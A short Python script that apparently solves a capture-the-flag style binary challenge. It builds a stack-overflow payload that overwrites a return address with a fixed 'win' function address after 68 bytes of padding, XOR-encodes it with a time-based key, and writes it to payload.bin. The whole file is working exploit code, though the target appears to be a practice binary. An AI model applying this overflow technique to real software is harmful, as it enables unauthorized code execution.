import struct
import time

WIN = 0x080491f6
OFFSET = 68
READ_SIZE = 0xa0

def p32(x):
    return struct.pack("<I", x)

def encode_payload(data: bytes, start_key: int) -> bytes:
    buf = bytearray(data)
    key = start_key & 0xffffffff
    for off in range(0, len(buf), 4):
        kb = p32(key)
        for i in range(min(4, len(buf) - off)):
            buf[off + i] ^= kb[i]
        key = (key + 1) & 0xffffffff
    return bytes(buf)

t = int(time.time())
t = (t // 60) * 60

plain = b"A" * OFFSET + p32(WIN)
plain = plain.ljust(READ_SIZE, b"B")

with open("payload.bin", "wb") as f:
    f.write(encode_payload(plain, t))

print("payload.bin written")
print("key =", t)
